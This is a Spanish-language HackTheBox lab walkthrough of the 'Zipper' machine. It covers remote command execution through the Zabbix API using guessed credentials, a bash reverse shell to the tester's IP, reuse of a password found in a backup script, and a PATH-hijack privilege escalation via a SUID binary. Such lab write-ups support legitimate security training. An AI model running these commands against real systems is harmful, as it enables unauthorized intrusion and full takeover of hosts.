---
title: Zipper
platform: HackTheBox
difficulty: Hard
os: Linux
releaseDate: 2018-10-20
date: 2026-12-02
publishedAt: 2026-12-05
tags: [zabbix, PathHijacking, service, SUID, Linux, Hard, HTB]
image: ./thumb.png
imageShape: round
userRank: 2343
rating: 4.8
---

---

# Descripcion

Zipper es una máquina Linux de dificultad dificil en Hack The Box que pone a prueba nuestros conocimientos de enumeración, explotación de servicios y escalada de privilegios. Durante el recorrido encontraremos una instalación de Zabbix cuya API permite ejecutar comandos remotamente tras obtener acceso autenticado. Una vez conseguido el acceso inicial, tendremos que localizar credenciales almacenadas en un script de backup para cambiar al usuario `zapper`. Finalmente, explotaremos un binario personalizado con permisos SUID vulnerable a un `PATH Hijacking` para conseguir acceso como `root`.

---

# Enumeracion

## Nmap

> Comenzamos realizando un escaneo de todos los puertos TCP para identificar los servicios expuestos en la máquina.

```bash
$ nmap -p- --open --min-rate 5000 -Pn -n -sS -v 10.129.1.198

Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-01 01:54 +0100
Initiating SYN Stealth Scan at 01:54
Scanning 10.129.1.198 [65535 ports]
Discovered open port 22/tcp on 10.129.1.198
Discovered open port 80/tcp on 10.129.1.198
Discovered open port 10050/tcp on 10.129.1.198
Completed SYN Stealth Scan at 01:55, 12.86s elapsed (65535 total ports)
Nmap scan report for 10.129.1.198
Host is up (0.052s latency).
Not shown: 65532 closed tcp ports (reset)
PORT      STATE SERVICE
22/tcp    open  ssh
80/tcp    open  http
10050/tcp open  zabbix-agent

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 12.99 seconds
           Raw packets sent: 65993 (2.904MB) | Rcvd: 65535 (2.621MB)
```

> Una vez identificados los puertos abiertos, vamos a realizar un segundo escaneo para obtener información más detallada sobre los servicios y sus versiones, además de ejecutar los scripts predeterminados de Nmap.

```bash
$ nmap -p22,80,10050 -sC -sV 10.129.1.198

Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-01 01:55 +0100
Nmap scan report for 10.129.1.198
Host is up (0.083s latency).

PORT      STATE SERVICE    VERSION
22/tcp    open  ssh        OpenSSH 7.6p1 Ubuntu 4 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 59:20:a3:a0:98:f2:a7:14:1e:08:e0:9b:81:72:99:0e (RSA)
|   256 aa:fe:25:f8:21:24:7c:fc:b5:4b:5f:05:24:69:4c:76 (ECDSA)
|_  256 89:28:37:e2:b6:cc:d5:80:38:1f:b2:6a:3a:c3:a1:84 (ED25519)
80/tcp    open  http       Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Apache2 Ubuntu Default Page: It works
10050/tcp open  tcpwrapped
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 13.17 seconds
```

# Web

> Vamos a utilizar WhatWeb para identificar las tecnologías y aplicaciones web que se están ejecutando en el servicio HTTP.


```bash
$ whatweb http://10.129.1.198

http://10.129.1.198 [200 OK] Apache[2.4.29], Country[RESERVED][ZZ], HTTPServer[Ubuntu Linux][Apache/2.4.29 (Ubuntu)], IP[10.129.1.198], Title[Apache2 Ubuntu Default Page: It works]
```

- Web

![Pasted-image-20261201024517.png](./Images/Pasted-image-20261201024517.png)

> Al acceder al directorio principal, nos encontramos con la página por defecto de `Apache2`. Como hemos visto durante el escaneo de puertos, también parece que hay un servicio `Zabbix` instalado. Vamos a probar a acceder a su ruta habitual, `/zabbix`, para comprobar si podemos interactuar con él.

![Pasted-image-20261201024614.png](./Images/Pasted-image-20261201024614.png)

## Zabbix

> Conseguimos acceder al panel de inicio de sesión de `Zabbix`.

>[!NOTE]
>**Zabbix** es una solución de monitorización de infraestructura IT de **código abierto** y nivel empresarial, diseñada para supervisar en tiempo real el rendimiento, la disponibilidad y el estado de servidores, redes, aplicaciones y bases de datos.
>
>Fue creado originalmente por **Alexei Vladishev** y lanzado en 2001. Actualmente, su desarrollo está a cargo de la empresa Zabbix SIA.

> Si pulsamos en la opción `Sign in as guest`, podremos acceder al `dashboard` sin necesidad de autenticarnos. Si nos desplazamos hasta la parte inferior de la página, encontramos la versión que está utilizando el servicio: `3.0.21`.

![Pasted-image-20261201024815.png](./Images/Pasted-image-20261201024815.png)

> No encontramos ningún exploit para esta versión que encaje con el contexto de la máquina. Por tanto, vamos a seguir enumerando la información disponible en el `dashboard`.

> Si accedemos a la pestaña `Triggers`, encontramos una entrada que llama nuestra atención:

![Pasted-image-20261201030517.png](./Images/Pasted-image-20261201030517.png)

> El nombre `Zapper` podría corresponder a un usuario del sistema. Vamos a probar si podemos autenticarnos utilizando las credenciales `zapper:zapper`.

![Pasted-image-20261201030612.png](./Images/Pasted-image-20261201030612.png)

> Al intentarlo, recibimos un error indicando que la interfaz `GUI` está deshabilitada. Sin embargo, parece que las credenciales podrían ser correctas.
>
> Investigando un poco, descubrimos que `Zabbix` dispone de una `API` que permite interactuar con el servicio mediante peticiones HTTP. Vamos a probar a autenticarnos a través de ella.
>
> Aquí dejo la documentación oficial de la API de `Zabbix`:

```text
https://www.zabbix.com/documentation/3.0/en/manual/api/reference
```

```bash
$ curl -s -X POST http://10.129.1.198/zabbix/api_jsonrpc.php \
-H 'Content-Type: application/json-rpc' \
-d '{"jsonrpc":"2.0","method":"user.login","params":{"user":"zapper","password":"zapper"},"id":1}'

{"jsonrpc":"2.0","result":"c1f520262a7bb22bee0879db8ab49eef","id":1}%   
```

# Shell como zabbix

## Ejecucion de scripts desde API

> La autenticación se realiza correctamente y la API nos devuelve un token de sesión que podremos utilizar para realizar posteriores peticiones autenticadas.
>
> Ahora vamos a aprovechar la API de `Zabbix` para enumerar los `hosts` registrados en el servicio.

```bash
$ curl -s -X POST http://10.129.1.198/zabbix/api_jsonrpc.php \
  -H 'Content-Type: application/json-rpc' \
  -d '{"jsonrpc":"2.0","method":"host.get","params":{"output":["hostid","host","name","status"],"selectInterfaces":["ip","port"]},"auth":"c1f520262a7bb22bee0879db8ab49eef","id":2}'| jq

{
  "jsonrpc": "2.0",
  "result": [
    {
      "hostid": "10105",
      "host": "Zabbix",
      "name": "Zabbix",
      "status": "0",
      "interfaces": [
        {
          "ip": "127.0.0.1",
          "port": "10050"
        }
      ]
    },
    {
      "hostid": "10106",
      "host": "Zipper",
      "name": "Zipper",
      "status": "0",
      "interfaces": [
        {
          "ip": "172.17.0.1",
          "port": "10050"
        }
      ]
    }
  ],
  "id": 2
}
```

> Encontramos dos `hosts`: uno llamado `Zabbix` y otro llamado `Zipper`. Nos interesa especialmente este último, así que vamos a continuar enumerando la configuración del servicio.
>
> En este caso, vamos a consultar los `scripts` registrados en `Zabbix` mediante el método `script.get`.

```bash
$ curl -s http://10.129.1.198/zabbix/api_jsonrpc.php -H "Content-Type: application/json-rpc" -d '{"jsonrpc":"2.0", "method":"script.get", "id":1, "auth":"c1f520262a7bb22bee0879db8ab49eef", "params":{}}' | jq

{
  "jsonrpc": "2.0",
  "result": [
    {
      "scriptid": "1",
      "name": "Ping",
      "command": "/bin/ping -c 3 {HOST.CONN} 2>&1",
      "host_access": "2",
      "usrgrpid": "0",
      "groupid": "0",
      "description": "",
      "confirmation": "",
      "type": "0",
      "execute_on": "1"
    },
    {
      "scriptid": "2",
      "name": "Traceroute",
      "command": "/usr/bin/traceroute {HOST.CONN} 2>&1",
      "host_access": "2",
      "usrgrpid": "0",
      "groupid": "0",
      "description": "",
      "confirmation": "",
      "type": "0",
      "execute_on": "1"
    },
    {
      "scriptid": "3",
      "name": "Detect operating system",
      "command": "sudo /usr/bin/nmap -O {HOST.CONN} 2>&1",
      "host_access": "2",
      "usrgrpid": "7",
      "groupid": "0",
      "description": "",
      "confirmation": "",
      "type": "0",
      "execute_on": "1"
    }
  ],
  "id": 1
}
```

## RCE

> Ahora vamos a probar a crear nuestro propio `script`. Para comprobar que podemos ejecutar comandos en el sistema remoto, empezaremos utilizando `id`.

```bash
$ curl -s http://10.129.1.198/zabbix/api_jsonrpc.php -H "Content-Type: application/json-rpc" -d '{"jsonrpc":"2.0", "method":"script.create", "id":1, "auth":"c1f520262a7bb22bee0879db8ab49eef", "params":{"command": "id", "name": "test", "execute_on": 0}}' | jq

{
  "jsonrpc": "2.0",
  "result": {
    "scriptids": [
      "4"
    ]
  },
  "id": 1
}
```

>[!WARNING]
>`execute_on` debe establecerse en `0` para que el comando se ejecute en el equipo del `host` seleccionado. Si no especificamos este parámetro, su valor por defecto será `1`, lo que hará que el comando se ejecute en el servidor de `Zabbix`.

> Una vez creado el `script`, vamos a ejecutarlo.
>
> Para ello necesitamos el `hostid`, que obtuvimos anteriormente al enumerar los `hosts` disponibles. En este caso, seleccionamos el correspondiente a `Zipper`, cuyo identificador es `10106`.

```bash
$ curl -s http://10.129.1.198/zabbix/api_jsonrpc.php -H "Content-Type: application/json-rpc" -d '{"jsonrpc":"2.0", "method":"script.execute", "id":1, "auth":"c1f520262a7bb22bee0879db8ab49eef", "params":{"hostid": 10106, "scriptid": 4}}' | jq

{
  "jsonrpc": "2.0",
  "result": {
    "response": "success",
    "value": "uid=107(zabbix) gid=113(zabbix) groups=113(zabbix)"
  },
  "id": 1
}
```

> La ejecución se realiza correctamente y recibimos la salida del comando `id`. Como podemos comprobar, estamos ejecutando comandos en el sistema remoto con los privilegios del usuario `zabbix`.
>
> Ahora que hemos confirmado la ejecución remota de comandos, vamos a crear otro `script` para obtener una `reverse shell`.

```bash
$ curl -s http://10.129.1.198/zabbix/api_jsonrpc.php -H "Content-Type: application/json-rpc" -d '{"jsonrpc":"2.0", "method":"script.create", "id":1, "auth":"c1f520262a7bb22bee0879db8ab49eef", "params":{"command": "bash -c \"bash -i >& /dev/tcp/10.10.15.170/7777 0>&1 &\"", "name": "test3", "execute_on": 0}}' | jq

{
  "jsonrpc": "2.0",
  "result": {
    "scriptids": [
      "7"
    ]
  },
  "id": 1
}
```

> Antes de ejecutar el comando, vamos a preparar un listener con `nc` para recibir la conexión entrante.

```bash
nc -nvlp 7777
```

- Ejecutamos el comando:

```bash
curl -s http://10.129.1.198/zabbix/api_jsonrpc.php -H "Content-Type: application/json-rpc" -d '{"jsonrpc":"2.0", "method":"script.execute", "id":1, "auth":"c1f520262a7bb22bee0879db8ab49eef","params":{"hostid": 10106, "scriptid": 7}}' | jq
```

![Pasted-image-20261202022049.png](./Images/Pasted-image-20261202022049.png)

# Shell como zapper

## Enumeracion

> Recibimos correctamente una `shell` con los privilegios del usuario `zabbix`.
>
> Ahora vamos a comenzar a enumerar los usuarios del sistema y sus respectivos directorios.

```bash
$ ls -la /home

drwxr-xr-x  3 root   root   4096 Sep  8  2018 .
drwxr-xr-x 22 root   root   4096 Sep 26  2022 ..
drwxr-xr-x  6 zapper zapper 4096 Sep 26  2022 zapper
```

```bash
$ cat /etc/passwd | grep "sh"

root:x:0:0:root:/root:/bin/bash
zapper:x:1000:1000:zapper,,,:/home/zapper:/bin/bash
sshd:x:106:65534::/run/sshd:/usr/sbin/nologin
```

> Encontramos al usuario `zapper`, que tiene asignada una `bash` como shell. Además, podemos acceder a su directorio personal, así que vamos a investigarlo.

```bash
$ ls -la /home/zapper

total 48
drwxr-xr-x 6 zapper zapper 4096 Sep 26  2022 .
drwxr-xr-x 3 root   root   4096 Sep  8  2018 ..
lrwxrwxrwx 1 root   root      9 Sep 26  2022 .bash_history -> /dev/null
-rw-r--r-- 1 zapper zapper  220 Sep  8  2018 .bash_logout
-rw-r--r-- 1 zapper zapper 4699 Sep  8  2018 .bashrc
drwx------ 2 zapper zapper 4096 Sep  8  2018 .cache
drwxrwxr-x 3 zapper zapper 4096 Sep  8  2018 .local
-rw-r--r-- 1 zapper zapper  807 Sep  8  2018 .profile
-rw-rw-r-- 1 zapper zapper   66 Sep  8  2018 .selected_editor
drwx------ 2 zapper zapper 4096 Sep  8  2018 .ssh
-rw------- 1 zapper zapper   33 Nov 30 19:53 user.txt
drwxrwxr-x 2 zapper zapper 4096 Sep  8  2018 utils
```

> Dentro del directorio encontramos una carpeta llamada `utils` a la que también tenemos acceso. Vamos a entrar para comprobar qué archivos contiene.

```bash
total 20
drwxrwxr-x 2 zapper zapper 4096 Sep  8  2018 .
drwxr-xr-x 6 zapper zapper 4096 Sep 26  2022 ..
-rwxr-xr-x 1 zapper zapper  194 Sep  8  2018 backup.sh
-rwsr-sr-x 1 root   root   7556 Sep  8  2018 zabbix-service
```

## Credenciales expuestas

> Comprobamos el contenido del archivo `backup.sh`:

```sh
#!/bin/bash

# Quick script to backup all utilities in this folder to /backups

/usr/bin/7z a /backups/zapper_backup-$(/bin/date +%F).7z -pZippityDoDah /home/zapper/utils/* &>/dev/null
```

> Se trata de un script que genera una copia de seguridad de todos los archivos de la carpeta `utils` y la almacena en `/backups`.
>
> Al analizar el comando, encontramos que el archivo comprimido se protege con la contraseña `ZippityDoDah`. Vamos a probar si podemos utilizarla para acceder al sistema como el usuario `zapper`.

```text
user: zapper
pass: ZippityDoDah
```

![Pasted-image-20261202023558.png](./Images/Pasted-image-20261202023558.png)

# Shell como root

## Enumeracion

> Conseguimos acceder al sistema como el usuario `zapper`. El siguiente paso será comprobar si dispone de permisos para ejecutar comandos como `root` mediante `sudo`.

```bash
$ sudo -l
[sudo] password for zapper: 
Sorry, user zapper may not run sudo on zipper.
```

> No tenemos permisos para ejecutar comandos mediante `sudo`, así que vamos a buscar otros posibles vectores de escalada de privilegios.
>
> Para ello, enumeramos los archivos del sistema que tienen activo el bit `SUID`.

```bash
$ find / -perm -4000 2>/dev/null

/home/zapper/utils/zabbix-service
/bin/ntfs-3g
/bin/umount
/bin/fusermount
/bin/ping
/bin/su
/bin/mount
/usr/bin/passwd
/usr/bin/chsh
/usr/bin/chfn
/usr/bin/sudo
/usr/bin/newgrp
/usr/bin/gpasswd
/usr/bin/traceroute6.iputils
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/eject/dmcrypt-get-device
/usr/lib/vmware-tools/bin32/vmware-user-suid-wrapper
/usr/lib/vmware-tools/bin64/vmware-user-suid-wrapper
```

## Zabbix-service - Path Hijacking

> Entre los resultados encontramos el binario `zabbix-service`, que tiene activo el bit `SUID` y pertenece al usuario `root`.
>
> Vamos a analizar su contenido utilizando `strings` para identificar posibles llamadas a comandos del sistema que podamos aprovechar.

```bash
$ strings zabbix-service
```

![Pasted-image-20261202024236.png](./Images/Pasted-image-20261202024236.png)

> Observamos que el binario realiza una llamada a `systemctl` sin especificar su ruta absoluta. Esto significa que la resolución del ejecutable depende de las rutas definidas en la variable de entorno `PATH`.
>
> Podemos aprovechar este comportamiento mediante un `PATH Hijacking`. La idea consiste en modificar el `PATH` para que el sistema busque primero en `/tmp` y crear allí un ejecutable llamado `systemctl` que realice una acción con los privilegios del binario vulnerable.
>
> En nuestro caso, vamos a utilizarlo para otorgar permisos `SUID` a `/bin/bash`.

- Añadimos `/tmp` al principio de la variable `PATH`:

```bash
$ export PATH=/tmp:$PATH
```

- Creamos un archivo llamado `systemctl` dentro de `/tmp` con el siguiente contenido:

```bash
#!/bin/bash

chmod +s /bin/bash
```

- Le damos permisos de ejecución:

```bash
$ chmod +x /tmp/systemctl
```

- Ejecutamos el binario `zabbix-service` y seleccionamos la opción `start`:

```bash
$ ./zabbix-service
```

- Comprobamos los permisos de `/bin/bash` para verificar que se ha aplicado el bit `SUID`:

```bash
$ ls -l /bin/bash
-rwsr-sr-x 1 root root 1235608 Apr  4  2018 /bin/bash
```

![Pasted-image-20261202025046.png](./Images/Pasted-image-20261202025046.png)

> Como podemos comprobar, el bit `SUID` se ha establecido correctamente en `/bin/bash`. Al pertenecer el binario a `root`, podemos aprovechar este comportamiento para obtener una shell con privilegios elevados.
>
> Vamos a ejecutarlo utilizando la opción `-p`, que permite conservar los privilegios efectivos:

```bash
bash -p
```

![Pasted-image-20261202025111.png](./Images/Pasted-image-20261202025111.png)

> Conseguimos obtener acceso al sistema como `root`, completando así la escalada de privilegios.